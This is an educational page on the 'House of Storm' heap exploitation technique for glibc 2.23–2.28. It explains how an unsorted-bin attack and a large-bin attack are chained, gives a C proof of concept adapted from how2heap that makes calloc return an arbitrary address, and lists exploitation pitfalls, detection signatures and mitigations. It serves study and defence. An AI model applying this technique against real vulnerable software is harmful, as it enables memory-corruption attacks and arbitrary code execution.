# House of Storm

> Combine an unsorted-bin attack and a large-bin attack so the allocator forges a fake chunk size at a controlled address and then hands that arbitrary address back from `malloc`/`calloc`.

## Mechanism

!!! note "Invariant: unsorted-bin unlink trusts `bk`, large-bin insert writes via `bk_nextsize`"
    House of Storm chains the two write primitives that pre-2.29 glibc exposes
    when a single freed chunk lives in both the unsorted bin and the large bin
    code paths during one `_int_malloc` scan:

    1. **Unsorted-bin attack (controls *where* a chunk is returned).** When
       `_int_malloc` walks the unsorted bin it unlinks `victim` by writing
       `bck = victim->bk; unsorted_chunks->bk = bck; bck->fd = unsorted_chunks`.
       By overwriting `unsorted_bin->bk` with `fake_chunk = target - 0x10`, the
       attacker stages `target` to be the next chunk pulled out — *but only if*
       its `size` field matches the request. On its own this is the classic
       unsorted-bin write of a libc pointer; here it is repurposed as a
       "return this address" primitive.

    2. **Large-bin attack (forges the *size* at `target`).** In the same scan,
       the larger chunk is inserted into a large bin. The insertion code does
       `fwd->bk_nextsize->fd_nextsize = victim` (and similar), which is an
       *attacker-controlled write of a heap pointer to a chosen address*. By
       pointing `large_bin->bk_nextsize` at `fake_chunk - 0x18 - shift`, the
       written heap pointer lands **misaligned** so that its high bytes appear
       at `target`'s size offset, synthesizing a valid `size` (e.g. `0x000056...`
       reads as a plausible chunk size).

    3. **The convergence.** Once the large-bin write has placed a sane size at
       `target`, the unsorted-bin scan re-examines the chunk reachable via the
       corrupted `bk`, sees a matching size, and returns `target` to the caller.
       The result is **arbitrary chunk allocation** at a known writable address.

    The attack needs the **tcache filled** for the target size (so tcache
    *stashing* doesn't short-circuit the unsorted/large-bin logic), the target
    size must avoid setting `IS_MMAPPED`/`NON_MAIN_ARENA` bits, and it works on
    **glibc 2.23–2.28**: a 2.29 hardening of the unsorted-bin unlink
    (`bck->fd != unsorted_chunks` check) kills it.

## Walkthrough

Adapted from Maxwell "Strikeout" Dulin's shellphish/how2heap `house_of_storm.c`.
The unsorted-bin chunk must be **larger** than the large-bin chunk, and the
allocation size is derived from the heap base so the misaligned write produces a
valid size.

```c
char target[0x60];                      // the address we want malloc to return
char *unsorted_bin, *large_bin, *ptr;

// 1) An unsorted-bin chunk (bigger) and a large-bin chunk (smaller).
unsorted_bin = malloc(0x4e8); malloc(0x18);   // guard against top consolidation
// ... compute alloc_size from (unsorted_bin >> shift) so the forged size matches
large_bin = malloc(0x4d8); malloc(0x18);

// 2) Sort them into their bins.
free(large_bin);  free(unsorted_bin);
unsorted_bin = malloc(0x4e8);                  // pushes large_bin into large bin
free(unsorted_bin);                            // unsorted_bin back to unsorted bin

char *fake_chunk = target - 0x10;

// 3) Unsorted-bin attack: bk -> target's fake chunk header.
((size_t *)unsorted_bin)[1] = (size_t)fake_chunk;        // unsorted->bk

// 4) Large-bin attack: fd and bk_nextsize craft the size write.
((size_t *)large_bin)[1] = (size_t)fake_chunk + 8;       // large->bk
((size_t *)large_bin)[3] = (size_t)fake_chunk - 0x18 - shift_amount; // bk_nextsize

// 5) Trigger. calloc bypasses tcache; the scan writes the size, then returns target.
ptr = calloc(alloc_size, 1);
strncpy(ptr, "ABCDEFG", 0x58 - 1);             // ptr aliases target[]
// printf("%s\n", target) now shows "ABCDEFG"  -> arbitrary chunk obtained
```

!!! warning "Footguns"
    - **`alloc_size` derivation is load-bearing.** The forged size at `target`
      comes from the *upper bytes of the heap address* written misaligned. You
      must pick the request size to equal that synthesized value, or the
      unsorted scan rejects the chunk (*"malloc(): memory corruption"*).
    - **PIE vs non-PIE offset.** The `bk_nextsize` offset differs (commonly 5 vs
      2 in the misalignment shift) because the heap-pointer width that lands at
      `target` changes.
    - **Tcache stashing.** If the target size is a tcache size (0x20–0x410) and
      the bin is *not* full, glibc stashes from the unsorted/small bin into
      tcache and the convergence never happens — fill all 7 slots first.
    - **Use `calloc`, not `malloc`,** to skip the tcache fast path on the final
      allocation.

??? example "gdb view of the two corrupted bins"
    ```text
    pwndbg> bins
    unsortedbin
    all: 0x...->bk = 0x601060 (&target-0x10)   # unsorted-bin attack target
    largebins
    0x4d0: 0x...  bk_nextsize -> 0x601048       # large-bin write target
    ```
    After `calloc`, `target` holds a forged size (e.g. `0x55...`), and the
    returned pointer equals `target`.

## Detection

- An unsorted-bin `bk` or large-bin `bk_nextsize`/`fd_nextsize` pointing at
  non-heap writable memory (bss/global/stack) is the signature.
- A chunk appearing simultaneously consistent with unsorted and large-bin
  insertion in one scan is anomalous; heap-integrity tooling (e.g. glibc
  `tcache`/`malloc` consistency aborts) often catches the resulting size
  mismatch.

## Mitigation

- **glibc ≥ 2.29** adds the unsorted-bin check `bck->fd != unsorted_chunks` and
  the large-bin insertion sanity checks (`fwd->bk_nextsize->fd_nextsize` guard),
  which break the convergence — the technique is effectively dead upstream.
- Filling/limiting attacker control of bin pointers (e.g. via guarded metadata)
  prevents the unlink/insert writes the attack depends on.

## References

- [shellphish/how2heap — glibc_2.27/house_of_storm.c (Maxwell Dulin)](https://github.com/shellphish/how2heap/blob/master/glibc_2.27/house_of_storm.c)
- [shellphish/how2heap — repository](https://github.com/shellphish/how2heap)
